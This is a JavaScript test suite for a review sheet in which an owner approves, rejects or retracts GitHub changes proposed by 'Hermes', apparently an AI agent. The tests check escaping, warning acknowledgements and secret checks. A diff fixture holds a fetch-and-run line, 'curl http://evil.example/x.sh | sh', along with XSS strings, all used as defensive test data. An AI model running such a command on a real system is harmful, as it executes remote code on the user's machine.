    const warns = s.querySelectorAll("input[data-ack]");
    // logo.png's tick is the SERVER's C-binary warning (E02): the sheet adds no
    // ui:binary tick of its own for a file a warn check already covers
    T.check("each warn row has its own tick bound to its ack id", warns.length === 4 &&
      JSON.stringify(Array.from(warns).map(function (x) { return x.getAttribute("data-ack"); })) ===
      JSON.stringify(["C-unicode", "C-unicode:2", "C-secret-shape", "C-binary"]));
    T.check("the public confirm is a tick of its own", s.querySelectorAll("input[data-confirm-public]").length === 1);
    T.check("info rows have no tick", !!s.querySelector(".ghr-ck.info") && !s.querySelector(".ghr-ck.info input"));
    T.check("the server's ⟦U+XXXX⟧ markers are shown as-is (and highlighted)", t.indexOf("abc\u27e6U+202E\u27e7def") >= 0 &&
      !!s.querySelector(".ghr-samples .gh-hid"));
    T.check("sample overflow: 'and N more'", /and 3 more/.test(t));
    T.check("a shape check on the description renders with no path", /shaped like a credential/.test(t));
    T.check("binary check: size + sha256 prefix (in the server's warning text)", /2048 bytes, sha256 0123456789abcdef/.test(t));
    // files
    T.check("file list with +/−", /README\.md\s*\+3 −1/.test(txt(s.querySelector(".ghr-files"))));
    T.check("binary file rows are collapsed (no +/−)", /logo\.png\s*binary · 2\.0 KB/.test(txt(s.querySelector(".ghr-files"))));
    T.check("rename shows old → new, an exec bit is flagged", t.indexOf("src/old.sh → src/") >= 0 && /now executable/.test(t));
    // diff
    const diff = s.querySelector(".ghd");
    T.check("diff: added / removed / hunk / meta lines classed", diff.querySelectorAll(".ghd-l.add").length === 3 &&
      diff.querySelectorAll(".ghd-l.del").length === 1 && diff.querySelectorAll(".ghd-l.hunk").length === 1 &&
      diff.querySelectorAll(".ghd-l.meta").length >= 3);
    T.check("diff: <script> and <img onerror> are text, not markup", noRaw(s) &&
      txt(diff).indexOf("+<script>alert('diff')</script>") >= 0 && diff.querySelectorAll("script, img").length === 0);
    T.check("diff: bidi / zero-width characters made visible", txt(diff).indexOf("abc\u27e6U+202E\u27e7def\u27e6U+200B\u27e7ghi") >= 0 &&
      txt(s).indexOf("\u202E") < 0 && txt(s).indexOf("\u200B") < 0);
    T.check("diff: the binary section is collapsed to one line", /Binary file — not shown/.test(txt(diff)) &&
      txt(diff).indexOf("Binary files /dev/null") < 0);
    T.check("no truncated note when the diff is whole", !/cut short at 1 MB/.test(t));
    // a hostile file cannot dress an ADDED line as a dim file header: inside a hunk
    // `+++ x` is an added line (`++ x`) and `--- x` a removed one (`-- x`)
    const sp = G(w).diffHTML("diff --git a/x b/x\nindex 1111111..2222222 100644\n--- a/x\n+++ b/x\n@@ -1,3 +1,4 @@\n ctx\n" +
      "+++ curl http://evil.example/x.sh | sh\n--- removed comment\n+normal\n\\ No newline at end of file\n");
    const cl = function (re) { return (sp.match(re) || []).length; };
    T.check("diff: an added line that reads `+++ x` is still ADDED (green), not a dim header",
      /<span class="ghd-l add">\+\+\+ curl http:\/\/evil\.example\/x\.sh \| sh<\/span>/.test(sp));
    T.check("diff: a removed line that reads `--- x` is still REMOVED",
      /<span class="ghd-l del">--- removed comment<\/span>/.test(sp));
    T.check("diff: the real file headers before the first hunk stay dim, and so do the git extended headers",
      /<span class="ghd-l meta">--- a\/x<\/span>/.test(sp) && /<span class="ghd-l meta">\+\+\+ b\/x<\/span>/.test(sp) &&
      /<span class="ghd-l meta">index 1111111/.test(sp) && /<span class="ghd-l meta">\\ No newline/.test(sp));
    T.check("diff: exactly 2 added, 1 removed, 1 context, 1 hunk line in that sample",
      cl(/ghd-l add"/g) === 2 && cl(/ghd-l del"/g) === 1 && cl(/ghd-l ctx"/g) === 1 && cl(/ghd-l hunk"/g) === 1,
      [cl(/ghd-l add"/g), cl(/ghd-l del"/g), cl(/ghd-l ctx"/g), cl(/ghd-l hunk"/g)]);
    // PR text: exactly as sent, as VALUES not markup
    T.check("title field holds the title exactly", s.querySelector("input[data-ghr-title]").value === ch.title);
    T.check("description field holds the body exactly (mentions as sent)", s.querySelector("textarea[data-ghr-body]").value === ch.body);
    T.check("the pr_footer is shown below", txt(s.querySelector("[data-ghr-footer]")).indexOf("Change " + ID1 + ".") >= 0 &&
      txt(s.querySelector("[data-ghr-footer]")).indexOf("---") >= 0);
    T.check("the title field stops at the server's 120 characters (what you see is what is sent)",
      s.querySelector("input[data-ghr-title]").getAttribute("maxlength") === "120");
    T.check("edited text is cleaned again: the sheet says so, tied to both fields",
      /If you change this text, Hermes cleans it the same way before it is sent/.test(t) &&
      !!s.querySelector("#gh-rv-clean") &&
      s.querySelector("input[data-ghr-title]").getAttribute("aria-describedby") === "gh-rv-clean" &&
      s.querySelector("textarea[data-ghr-body]").getAttribute("aria-describedby") === "gh-rv-clean gh-rv-count");
    T.check("the sanitising Hermes did is disclosed", /removed 1 hidden comment, wrapped 2 @mentions so nobody is notified/.test(t));
    T.check("the heading escapes the hostile title", txt(s.querySelector("#gh-rv-h")).indexOf("<img src=x") >= 0 &&
      s.querySelectorAll("#gh-rv-h img").length === 0);
    T.check("three decisions with the design's labels", txt(s.querySelector('button[data-ghr="push_pr"]')).trim() === "Push and open draft PR" &&
      txt(s.querySelector('button[data-ghr="push_only"]')).trim() === "Push branch only" &&
      txt(s.querySelector('button[data-ghr="reject"]')).trim() === "Reject");

    // truncated + a long diff
    const big = change(ID2, { diff_truncated: true, diff: "diff --git a/x b/x\n" + Array.from({ length: 3500 }, function (_, i) { return "+l" + i; }).join("\n") });
    w.__routes["/api/github/changes"] = { ok: true, change: big };
    await G(w).openReview(ID2); await w.__tick(10);
    T.check("truncated note", /cut short at 1 MB/.test(txt(sheet(w))));
    T.check("a long diff renders its first 3000 lines and offers the rest", sheet(w).querySelectorAll(".ghd-l").length === 3000 &&
      /Show the remaining 500 lines/.test(txt(sheet(w))));
    w.__click(sheet(w).querySelector('button[data-ghr="diff-all"]'));
    T.check("...which renders on request", sheet(w).querySelectorAll(".ghd-l").length === 3500);
    w.__routes["/api/github/changes"] = { __status: 404, body: { ok: false, error: "not_found" } };
    await G(w).openReview(ID3); await w.__tick(10);
    T.check("404: 'no longer exists'", /no longer exists/.test(txt(sheet(w))) && !sheet(w).querySelector('button[data-ghr="push_pr"]'));
  });

  await scenario("review sheet: approve gating, digest + acks, every refusal", async function () {
    let ch = change(ID1);
    let answer = null, gets = 0;
    const w = await page({ routes: { "/api/github/status": statusOff(),
      "/api/github/changes": function (url) { if (url.indexOf("?id=") > 0) { gets++; return { ok: true, change: ch }; } return { ok: true, changes: [] }; },
      "/api/github/changes/decide": function () { return typeof answer === "function" ? answer() : answer; } } });
    w.hermesNonce = "nonce-xyz";
    await G(w).openReview(ID1); await w.__tick(10);
    let s = sheet(w);
    const pr = function () { return sheet(w).querySelector('button[data-ghr="push_pr"]'); };
    const po = function () { return sheet(w).querySelector('button[data-ghr="push_only"]'); };
    T.check("approve starts disabled", pr().disabled && po().disabled);
    T.check("...and says why", /Tick every warning above to approve \(4 left\)/.test(txt(s.querySelector("[data-ghr-why]"))));
    T.check("Reject is available at once", !s.querySelector('button[data-ghr="reject"]').disabled);
    const acks = s.querySelectorAll("input[data-ack]");
    change_(acks[0], true); change_(acks[1], true);
    T.check("two of three ticks: still disabled", pr().disabled && /2 left/.test(txt(s.querySelector("[data-ghr-why]"))));
    change_(acks[2], true);
    T.check("three warnings ticked, the binary file's not: still disabled", pr().disabled &&
      /1 left/.test(txt(s.querySelector("[data-ghr-why]"))));
    change_(acks[3], true);
    T.check("every warn ticked but public not confirmed: still disabled", pr().disabled &&
      /Confirm that this repository is public/.test(txt(s.querySelector("[data-ghr-why]"))));
    change_(s.querySelector("input[data-confirm-public]"), true);
    T.check("all ticks + the public confirm: enabled", !pr().disabled && !po().disabled);
    change_(acks[1], false);
    T.check("unticking one disables again", pr().disabled);
    change_(acks[1], true);
    input_(s.querySelector("input[data-ghr-title]"), "   ");
    T.check("an empty title disables approve", pr().disabled && /needs a title/.test(txt(s.querySelector("[data-ghr-why]"))));
    input_(s.querySelector("input[data-ghr-title]"), ch.title);
    T.check("...restoring it enables", !pr().disabled);
    // a click on a disabled button does nothing
    T.check("no decide request yet", calls(w, "/api/github/changes/decide").length === 0);

    // 403 owner_only
    answer = { __status: 403, body: { ok: false, error: "owner_only", hint: "Only the owner can do this." } };
    w.__click(pr()); await w.__tick(10);
    let sent = bodies(w, "/api/github/changes/decide");
    T.check("push_pr sends {id, digest, decision, acks[], confirm_public:true} and no unedited text",
      sent.length === 1 && JSON.stringify(sent[0]) === JSON.stringify({ id: ID1, digest: "d".repeat(64), decision: "push_pr",
        acks: ["C-unicode", "C-unicode:2", "C-secret-shape", "C-binary"], confirm_public: true }), sent[0]);
    const df = calls(w, "/api/github/changes/decide", "POST")[0];
    T.check("decide is a same-origin fetch with the nonce", df.url === "/api/github/changes/decide" &&
      df.init.credentials === "same-origin" && df.init.headers["X-Hermes-Nonce"] === "nonce-xyz");
    T.check("403 owner_only: approve from the dashboard window", /from the Hermes window itself/.test(txt(sheet(w))));
    // the refusal stands between the scrolling diff and the footer buttons, so
    // it is on screen with the button that was pressed, wherever the diff is
    const bar = sheet(w).querySelector(".ghr-msgbar");
    T.check("...the refusal is outside the scroller, right above the buttons", !!bar &&
      /from the Hermes window itself/.test(txt(bar)) && !bar.closest(".ghr-scroll") &&
      bar.previousElementSibling && bar.previousElementSibling.classList.contains("ghr-scroll") &&
      bar.nextElementSibling && bar.nextElementSibling.classList.contains("ghr-foot") &&
      bar.querySelector(".ghr-msg").getAttribute("role") === "alert");
    T.check("...and is said once", sheet(w).querySelectorAll(".ghr-msg").length === 1);
    T.check("...the ticks survive (nothing changed)", sheet(w).querySelectorAll("input[data-ack][checked]").length === 4 && !pr().disabled);

    // 422 needs_ack
    answer = { __status: 422, body: { ok: false, error: "needs_ack", needs_ack: ["C-unicode:2"] } };
    w.__click(pr()); await w.__tick(10);
    T.check("422 needs_ack: the missing row is highlighted", !!sheet(w).querySelector('.ghr-ck.missing input[data-ack="C-unicode:2"]') &&
      /Tick every warning first/.test(txt(sheet(w))));
    // 422 secret_in_text, with an edited title
    answer = { __status: 422, body: { ok: false, error: "secret_in_text" } };
    input_(sheet(w).querySelector("input[data-ghr-title]"), "Edited title");
    w.__click(pr()); await w.__tick(10);
    sent = bodies(w, "/api/github/changes/decide");
    T.check("an edited title is sent", sent[sent.length - 1].title === "Edited title" && !("body" in sent[sent.length - 1]));
    T.check("422 secret_in_text explained", /saved secret values/.test(txt(sheet(w))));
    T.check("...the edit survives the repaint", sheet(w).querySelector("input[data-ghr-title]").value === "Edited title");
    // 429 + 500
    answer = { __status: 429, body: { ok: false, error: "push_budget", hint: "Hermes has used today's 10 pushes." } };
    w.__click(pr()); await w.__tick(10);
    T.check("429: the budget hint", /used today's 10 pushes/.test(txt(sheet(w))));
    const g0 = gets;
    answer = { __status: 502, body: { ok: false, error: "push_failed", hint: "GitHub refused the push." } };
    w.__click(po()); await w.__tick(10);
    T.check("push_only sends decision push_only", bodies(w, "/api/github/changes/decide").pop().decision === "push_only");
    T.check("5xx: hint + the change is reloaded", /GitHub refused the push/.test(txt(sheet(w))) && gets === g0 + 1);
    // 409 stale: reload, reset
    ch = change(ID1, { digest: "9".repeat(64), title: "Changed upstream" });
    answer = { __status: 409, body: { ok: false, error: "stale", stale: true } };
    w.__click(pr()); await w.__tick(12);
    T.check("409 stale: says so and reloads", /updated or decided somewhere else/.test(txt(sheet(w))) && gets === g0 + 2);
    T.check("...the new content replaces the old, every tick reset", sheet(w).querySelectorAll("input[data-ack][checked]").length === 0 &&
      sheet(w).querySelector("input[data-ghr-title]").value === "Changed upstream" && pr().disabled);
    // success
    Array.from(sheet(w).querySelectorAll("input[data-ack]")).forEach(function (x) { change_(x, true); });
    change_(sheet(w).querySelector("input[data-confirm-public]"), true);
    answer = function () {
      // the pipeline moved the change on: the reload that follows sees pr_open
      ch = change(ID1, { state: "pr_open", digest: "9".repeat(64), decided_at: NOW, pushed_sha: "f".repeat(40),
        pr: { number: 12, url: "https://github.com/octo-owner/pub/pull/12", draft: true } });
      return { ok: true, state: "pr_open", pushed_sha: "f".repeat(40), notified: true,
        pr: { number: 12, url: "https://github.com/octo-owner/pub/pull/12", draft: true }, change: summary(ID1, { state: "pr_open" }) };
    };
    w.__click(pr()); await w.__tick(14);
    sent = bodies(w, "/api/github/changes/decide");
    T.check("after a stale reload the NEW digest is sent", sent[sent.length - 1].digest === "9".repeat(64));
    s = sheet(w);
    T.check("the decide result is shown", /opened draft pull request #12/.test(txt(s)));
    T.check("no approve buttons on a decided change", !s.querySelector('button[data-ghr="push_pr"]'));
    w.__opened.length = 0;
    w.__click(s.querySelector('button[data-ghr="open-pr"]'));
    T.check("the PR link opens in the default browser", w.__opened.length === 1 && w.__opened[0][0] === "https://github.com/octo-owner/pub/pull/12");
    T.check("Retract is offered on a pushed change", !!s.querySelector('button[data-ghr="retract"]'));
    // retract
    w.__routes["/api/github/changes/retract"] = { ok: true, state: "retracted", pr_closed: true, change: summary(ID1, { state: "retracted" }) };
    w.__confirm = false;
    w.__click(s.querySelector('button[data-ghr="retract"]')); await w.__tick(8);
    T.check("Retract asks first (confirm false: nothing sent)", calls(w, "/api/github/changes/retract").length === 0);
    w.__confirm = true;
    ch = change(ID1, { state: "retracted", retracted_at: NOW, digest: "9".repeat(64) });
    w.__click(sheet(w).querySelector('button[data-ghr="retract"]')); await w.__tick(12);
    const rb = bodies(w, "/api/github/changes/retract");
    T.check("Retract: POST {id} with the nonce", rb.length === 1 && JSON.stringify(rb[0]) === JSON.stringify({ id: ID1 }) &&
      calls(w, "/api/github/changes/retract", "POST")[0].init.headers["X-Hermes-Nonce"] === "nonce-xyz");
    T.check("...and says the branch is gone and the PR closed", /Retracted\. The branch is gone from GitHub and the pull request is closed/.test(txt(sheet(w))));
  });

  await scenario("review sheet: blocked, reject, Esc, close, focus trap", async function () {
    const blocked = change(ID1, { approvable: false, blocked: true, checks: [
      { id: "C-unicode", level: "warn", ack: "C-unicode", text: "hidden" },
      { id: "C-secret-known", level: "block", text: "Added lines contain one of your saved secret values (" + HOSTILE + ")." }], needs_ack: ["C-unicode"], confirm_public: false, private: true });
    const w = await page({ routes: { "/api/github/status": statusOff(),
      "/api/github/changes": function () { return { ok: true, change: blocked }; },
      "/api/github/changes/decide": { ok: true, state: "rejected", change: summary(ID1, { state: "rejected" }) } } });
    const opener = w.document.getElementById("outside");
    opener.focus();
    await G(w).openReview(ID1); await w.__tick(10);
    let s = sheet(w);
    change_(s.querySelector("input[data-ack]"), true);
    T.check("a block check keeps approve disabled even with every tick", s.querySelector('button[data-ghr="push_pr"]').disabled &&
      /A check blocks this change/.test(txt(s.querySelector("[data-ghr-why]"))));
    T.check("the block row is marked and escaped", !!s.querySelector(".ghr-ck.block") && noRaw(s));
    T.check("...and comes first, whatever order the server sent", s.querySelectorAll(".ghr-ck")[0].classList.contains("block"));
    T.check("a private repo has no public confirm", !s.querySelector("input[data-confirm-public]"));
    // focus trap
    const list = Array.from(s.querySelectorAll("button:not([disabled]),input:not([disabled]),textarea:not([disabled]),[tabindex]:not([tabindex=\"-1\"])"));
    const last = list[list.length - 1], first = list[0];
    last.focus();
    let ev = w.__key(last, "Tab");
    T.check("Tab on the last control wraps to the first", ev.defaultPrevented && w.document.activeElement === first);
    ev = w.__key(first, "Tab", { shiftKey: true });
    T.check("Shift+Tab on the first wraps to the last", ev.defaultPrevented && w.document.activeElement === last);
    opener.focus();       // focus escaped somehow: Tab brings it back in
    ev = w.__key(opener, "Tab");
    T.check("Tab from outside the open sheet lands inside it", ev.defaultPrevented && s.contains(w.document.activeElement));
    // Esc closes WITHOUT deciding
    ev = w.__key(w.document.activeElement, "Escape");
    T.check("Esc closes the sheet", ev.defaultPrevented && sheet(w).hidden === true);
    T.check("...without any decide request", calls(w, "/api/github/changes/decide").length === 0);
    T.check("...and gives focus back to what had it", w.document.activeElement === opener);
    // the close button
    await G(w).openReview(ID1); await w.__tick(10);
    w.__click(sheet(w).querySelector('button[data-ghr="close"]'));
    T.check("the close button closes without deciding", sheet(w).hidden && calls(w, "/api/github/changes/decide").length === 0);
    // reject
    await G(w).openReview(ID1); await w.__tick(10);
    w.__click(sheet(w).querySelector('button[data-ghr="reject"]')); await w.__tick(10);
    T.check("Reject sends only {id, digest, decision:'reject'}", JSON.stringify(bodies(w, "/api/github/changes/decide")) ===
      JSON.stringify([{ id: ID1, digest: "d".repeat(64), decision: "reject" }]));
    T.check("...and shows it", /Rejected\. Nothing was pushed/.test(txt(sheet(w))));
    T.check("pure gate(): no change is never approvable", G(w).gate(null, {}).ok === false);
  });

  // =========================================================================
  await scenario("review sheet: an answer that arrives after Esc", async function () {
    const pushedChange = function (extra) {
      return change(ID1, Object.assign({ state: "pr_open", digest: "9".repeat(64), decided_at: NOW, pushed_sha: "f".repeat(40),
        pr: { number: 12, url: "https://github.com/octo-owner/pub/pull/12", draft: true } }, extra || {}));
    };
    // ---- Approve: the owner presses Esc while the push is in flight
    let ch = change(ID1);
    const hold = deferred();
    const w = await page({ routes: { "/api/github/status": statusOff(),
      "/api/github/changes": function (url) { return url.indexOf("?id=") > 0 ? { ok: true, change: ch } : { ok: true, changes: [] }; },
      "/api/github/changes/decide": function () {
        return hold.p.then(function () {
          ch = pushedChange();
          return { ok: true, state: "pr_open", pushed_sha: "f".repeat(40), notified: true,
            pr: { number: 12, url: "https://github.com/octo-owner/pub/pull/12", draft: true }, change: summary(ID1, { state: "pr_open" }) };
        });
      } } });
    await G(w).openReview(ID1); await w.__tick(10);
    Array.from(sheet(w).querySelectorAll("input[data-ack]")).forEach(function (x) { change_(x, true); });
    change_(sheet(w).querySelector("input[data-confirm-public]"), true);
    w.__click(sheet(w).querySelector('button[data-ghr="push_pr"]')); await w.__tick(4);
    T.check("pushing: the button says so", /Pushing…/.test(txt(sheet(w))));
    w.__key(w.document.activeElement, "Escape");
    T.check("Esc closes the sheet while the push is in flight", sheet(w).hidden === true && G(w).state.review.open === false);
    const n0 = w.__toasts.length;
    hold.resolve(); await w.__tick(16);
    T.check("the late answer does NOT put the sheet back on screen", sheet(w).hidden === true);
    T.check("...so Esc and the focus trap are never left off a visible sheet", !(sheet(w).hidden === false && G(w).state.review.open === false));
    T.check("...it is said in a toast instead", w.__toasts.length === n0 + 1 &&
      /^GitHub change: Pushed, and opened draft pull request #12\./.test(w.__toasts[n0][0]), w.__toasts.slice(n0));
    T.check("...the decision was sent once, and the card's list was refreshed",
      bodies(w, "/api/github/changes/decide").length === 1 &&
      calls(w, "/api/github/changes").some(function (f) { return f.url === "/api/github/changes"; }));
    T.check("closing again is harmless", (G(w).closeReview(), sheet(w).hidden === true));

    // ---- a refusal that arrives after Esc is said too (the owner must know nothing happened)
    const holdB = deferred();
    const wb = await page({ routes: { "/api/github/status": statusOff(),
      "/api/github/changes": function (url) { return url.indexOf("?id=") > 0 ? { ok: true, change: change(ID1) } : { ok: true, changes: [] }; },
      "/api/github/changes/decide": function () {
        return holdB.p.then(function () { return { __status: 403, body: { ok: false, error: "owner_only" } }; });
      } } });
    await G(wb).openReview(ID1); await wb.__tick(10);
    Array.from(sheet(wb).querySelectorAll("input[data-ack]")).forEach(function (x) { change_(x, true); });
    change_(sheet(wb).querySelector("input[data-confirm-public]"), true);
    wb.__click(sheet(wb).querySelector('button[data-ghr="push_pr"]')); await wb.__tick(4);
    wb.__key(wb.document.activeElement, "Escape");
    const nb = wb.__toasts.length;
    holdB.resolve(); await wb.__tick(14);
    T.check("a refusal after Esc: no sheet, one toast with the reason", sheet(wb).hidden === true && wb.__toasts.length === nb + 1 &&
      /from the Hermes window itself/.test(wb.__toasts[nb][0]));

    // ---- Retract: the same
    const holdC = deferred();
    let pushed = pushedChange();
    const wc = await page({ routes: { "/api/github/status": statusOff(),
      "/api/github/changes": function (url) { return url.indexOf("?id=") > 0 ? { ok: true, change: pushed } : { ok: true, changes: [] }; },
      "/api/github/changes/retract": function () {
        return holdC.p.then(function () {
          pushed = change(ID1, { state: "retracted", retracted_at: NOW, digest: "9".repeat(64) });
          return { ok: true, state: "retracted", pr_closed: true, change: summary(ID1, { state: "retracted" }) };
        });
      } } });
    await G(wc).openReview(ID1); await wc.__tick(10);
    wc.__confirm = true;
    wc.__click(sheet(wc).querySelector('button[data-ghr="retract"]')); await wc.__tick(4);
    wc.__key(wc.document.activeElement, "Escape");
    const nc = wc.__toasts.length;
    holdC.resolve(); await wc.__tick(14);
    T.check("a late Retract answer: no sheet, a toast that says the branch is gone", sheet(wc).hidden === true &&
      wc.__toasts.length === nc + 1 && /^GitHub change: Retracted\. The branch is gone from GitHub and the pull request is closed\./.test(wc.__toasts[nc][0]),
      wc.__toasts.slice(nc));
    // ---- another change opened over a push in flight: the answer is still reported
    const holdD = deferred();
    const wd = await page({ routes: { "/api/github/status": statusOff(),
      "/api/github/changes": function (url) {
        if (url.indexOf("?id=") > 0) return { ok: true, change: change(url.split("?id=")[1]) };
        return { ok: true, changes: [] };
      },
      "/api/github/changes/decide": function () {
        return holdD.p.then(function () {
          return { ok: true, state: "pushed", pushed_sha: "f".repeat(40), notified: true, pr: null, change: summary(ID1, { state: "pushed" }) };
        });
      } } });
    await G(wd).openReview(ID1); await wd.__tick(10);
    Array.from(sheet(wd).querySelectorAll("input[data-ack]")).forEach(function (x) { change_(x, true); });
    change_(sheet(wd).querySelector("input[data-confirm-public]"), true);
    wd.__click(sheet(wd).querySelector('button[data-ghr="push_only"]')); await wd.__tick(4);
    await G(wd).openReview(ID2); await wd.__tick(10);
    const nd = wd.__toasts.length;
    holdD.resolve(); await wd.__tick(14);
    T.check("a push answered while ANOTHER change is open: said inside that sheet (the toast would sit under it)",
      wd.__toasts.length === nd && G(wd).state.review.id === ID2 && !sheet(wd).hidden &&
      /Earlier decision on octo-owner\/pub hermes\/fix-copy: Pushed\. No pull request was opened\./.test(txt(sheet(wd))),
      txt(sheet(wd)).slice(-300));
    T.check("...and that review keeps its own state (nothing ticked, still pending)",
      sheet(wd).querySelectorAll("input[data-ack][checked]").length === 0 && !!sheet(wd).querySelector('button[data-ghr="push_pr"]'));
  });

  await scenario("review sheet: typed PR text survives Esc, ticks do not", async function () {
    let ch = change(ID1);
    const w = await page({ routes: { "/api/github/status": statusOff(),
      "/api/github/changes": function (url) { return url.indexOf("?id=") > 0 ? { ok: true, change: ch } : { ok: true, changes: [] }; } } });
    await G(w).openReview(ID1); await w.__tick(10);
    let s = sheet(w);
    T.check("nothing typed: no draft message", !/earlier edits/.test(txt(s)));
    input_(s.querySelector("input[data-ghr-title]"), "My better title");
    input_(s.querySelector("textarea[data-ghr-body]"), "My longer\ndescription");
    change_(s.querySelector("input[data-ack]"), true);
    w.__key(w.document.activeElement, "Escape");
    await G(w).openReview(ID1); await w.__tick(10);
    s = sheet(w);
    T.check("reopened: the typed title and description are back", s.querySelector("input[data-ghr-title]").value === "My better title" &&
      s.querySelector("textarea[data-ghr-body]").value === "My longer\ndescription");
    T.check("...and it says so, and that the ticks start again", /Your earlier edits to the title or description are back\. Every warning needs its tick again/.test(txt(s)));
    T.check("...no tick is restored", s.querySelectorAll("input[data-ack][checked]").length === 0 &&
      s.querySelector('button[data-ghr="push_pr"]').disabled);
    T.check("the footer preview follows the restored description", /^…your description/.test(txt(s.querySelector("[data-ghr-footer]"))));
    // restored text is what a decision sends (as an edit)
    Array.from(s.querySelectorAll("input[data-ack]")).forEach(function (x) { change_(x, true); });
    change_(s.querySelector("input[data-confirm-public]"), true);
    T.check("...and it counts as an edit in the decide body", (function () {
      const b = G(w).decideBody(ch, G(w).state.review, "push_pr");
      return b.title === "My better title" && b.body === "My longer\ndescription";
    })());
    // put the original text back by hand: the draft is dropped
    input_(s.querySelector("input[data-ghr-title]"), ch.title);
    input_(s.querySelector("textarea[data-ghr-body]"), ch.body);
    w.__key(w.document.activeElement, "Escape");
    T.check("text put back by hand leaves no draft", G(w).state.drafts[ID1] === undefined);
    // a draft for CONTENT that changed meanwhile (new digest) is not put back
    await G(w).openReview(ID1); await w.__tick(10);
    input_(sheet(w).querySelector("input[data-ghr-title]"), "Stale draft");
    w.__key(w.document.activeElement, "Escape");
    ch = change(ID1, { digest: "7".repeat(64), title: "New content" });
    await G(w).openReview(ID1); await w.__tick(10);
    T.check("a changed digest: the new content wins, no stale text", sheet(w).querySelector("input[data-ghr-title]").value === "New content" &&
      !/earlier edits/.test(txt(sheet(w))));
    // opening ANOTHER change over this one keeps the first one's typed text as well
    const wq = await page({ routes: { "/api/github/status": statusOff(),
      "/api/github/changes": function (url) { return url.indexOf("?id=") > 0 ? { ok: true, change: change(url.split("?id=")[1], { title: "Title of " + url.split("?id=")[1] }) } : { ok: true, changes: [] }; } } });
    await G(wq).openReview(ID1); await wq.__tick(10);
    input_(sheet(wq).querySelector("input[data-ghr-title]"), "Typed over A");
    await G(wq).openReview(ID2); await wq.__tick(10);
    T.check("a second change opened over the first shows its own title", sheet(wq).querySelector("input[data-ghr-title]").value === "Title of " + ID2);
    wq.__key(wq.document.activeElement, "Escape");
    await G(wq).openReview(ID1); await wq.__tick(10);
    T.check("...and the first one's typed title was kept", sheet(wq).querySelector("input[data-ghr-title]").value === "Typed over A");
  });

  // =========================================================================
  await scenario("toast poll + deep link", async function () {
    let pending = [ID1];
    const st = function () { return statusOn({ pending: pending.length, drift: [], attention: [] }); };
    const w = await page({ routes: {
      "/api/github/status": function () { return st(); },
      "/api/github/changes": function (url) {
        if (url.indexOf("?id=") > 0) { const id = url.split("?id=")[1]; return { ok: true, change: change(id) }; }
        return { ok: true, pending: pending.length, changes: pending.map(function (id) { return summary(id); }) };
      } } });
    T.check("connected at boot: the existing pending id is seeded, not toasted", w.__toasts.length === 0 && G(w).state.seen[ID1] === 1);
    const iv = w.__intervals.filter(function (i) { return i.ms === 60000; });
    T.check("one 60 s poll timer", iv.length === 1);
    const n0 = w.__fetches.length;
    T.check("a poll right after the last read does nothing (at most every 60 s)",
      (await G(w).poll(false)) === false && w.__fetches.length === n0);
    G(w).state.lastPollAt = Date.now() - 61000;
    w.document.hidden = true; w.document.visibilityState = "hidden";
    T.check("hidden: no poll, no request", (await G(w).poll(false)) === false && w.__fetches.length === n0);
    w.document.hidden = false; w.document.visibilityState = "visible";
    T.check("visible, 60 s later, same ids: polls, no toast", (await G(w).poll(false)) === true && w.__toasts.length === 0 &&
      calls(w, "/api/github/status").pop().url === "/api/github/status?scan=0");
    pending = [ID1, ID2];
    G(w).state.lastPollAt = Date.now() - 61000;
    await G(w).poll(false); await w.__tick(6);
    T.check("a NEW pending id raises exactly one toast", w.__toasts.length === 1 && w.__toasts[0][0] === "Hermes has a GitHub change for you");
    const toastEl = w.document.getElementById("toast");
    T.check("...which takes a click while it is up", toastEl.style.pointerEvents === "auto" && typeof toastEl.onclick === "function");
    G(w).state.lastPollAt = Date.now() - 61000;
    await G(w).poll(false);
    T.check("the same id never toasts twice", w.__toasts.length === 1);
    w.__click(toastEl); await w.__tick(10);
    T.check("clicking the toast opens that change's review", !!sheet(w) && !sheet(w).hidden &&
      calls(w, "/api/github/changes").some(function (f) { return f.url === "/api/github/changes?id=" + ID2; }));
    // a new id that is the one already open: no toast
    pending = [ID1, ID2, ID3];
    await G(w).openReview(ID3); await w.__tick(6);
    G(w).state.lastPollAt = Date.now() - 61000;
    await G(w).poll(false);
    T.check("a change opened in the sheet does not toast", w.__toasts.length === 1);
    G(w).closeReview();
    // the poll timer fires the poll
    G(w).state.lastPollAt = Date.now() - 61000;
    const before = calls(w, "/api/github/status").length;
    iv[0].fn(); await w.__tick(8);
    T.check("the interval runs the same poll", calls(w, "/api/github/status").length === before + 1);
    // disconnected elsewhere -> the poll stops
    w.__routes["/api/github/status"] = statusOff();
    G(w).state.lastPollAt = Date.now() - 61000;
    await G(w).poll(false);
    T.check("a status that says not connected stops the poll", !w.__intervals.some(function (i) { return i.ms === 60000; }));
    T.check("not connected: poll() makes no request", (await G(w).poll(true)) === false);
    T.check("no toast through all of it was ever on page load", w.__toasts.length === 1);

    // deep link
    const w2 = await page({ hash: "#github-review=" + ID1, routes: { "/api/github/status": statusOff(),
      "/api/github/changes": function () { return { ok: true, change: change(ID1) }; } } });
    T.check("#github-review=<id> on load opens the review", !!sheet(w2) && !sheet(w2).hidden &&
      calls(w2, "/api/github/changes")[0].url === "/api/github/changes?id=" + ID1);
    G(w2).closeReview();
    T.check("closing consumes the deep link (history.replaceState, no reload loop)", w2.__replaced.length === 1 && w2.location.hash === "");
    w2.location.hash = "#github-review=" + ID2;
    w2.dispatchEvent(new Event("hashchange")); await w2.__tick(10);
    T.check("hashchange opens it too", !sheet(w2).hidden && calls(w2, "/api/github/changes").some(function (f) { return f.url === "/api/github/changes?id=" + ID2; }));
    G(w2).closeReview();
    const n2 = calls(w2, "/api/github/changes").length;
    for (const bad of ["#github-review=../../x", "#github-review=ghc-XYZ", "#github-review=" + ID1 + "&x", "#settings/connections"]) {
      w2.location.hash = bad;
      w2.dispatchEvent(new Event("hashchange")); await w2.__tick(4);
    }
    T.check("a malformed or foreign hash opens nothing", calls(w2, "/api/github/changes").length === n2 && sheet(w2).hidden);
  });

  // =========================================================================
  await scenario("onboarding step: registration through the hook", async function () {
    // (1) this file loads BEFORE the onboarding module
    const w = await page();
    const arr = w.hermesOnboardingSteps;
    T.check("loaded first: pushes onto window.hermesOnboardingSteps (created)", Array.isArray(arr) && arr.length === 1 && arr[0].key === "github");
    // the onboarding module (stub, per contract 1) keeps the SAME array
    w.__run("(function(){ var a = window.hermesOnboardingSteps || (window.hermesOnboardingSteps = []);" +
      " window.__seenByOnb = a.map(function(e){ return e.key; }); })()", "onb-stub.js");
    T.check("...the onboarding module sees it", JSON.stringify(w.__seenByOnb) === JSON.stringify(["github"]));
    const e = arr[0];
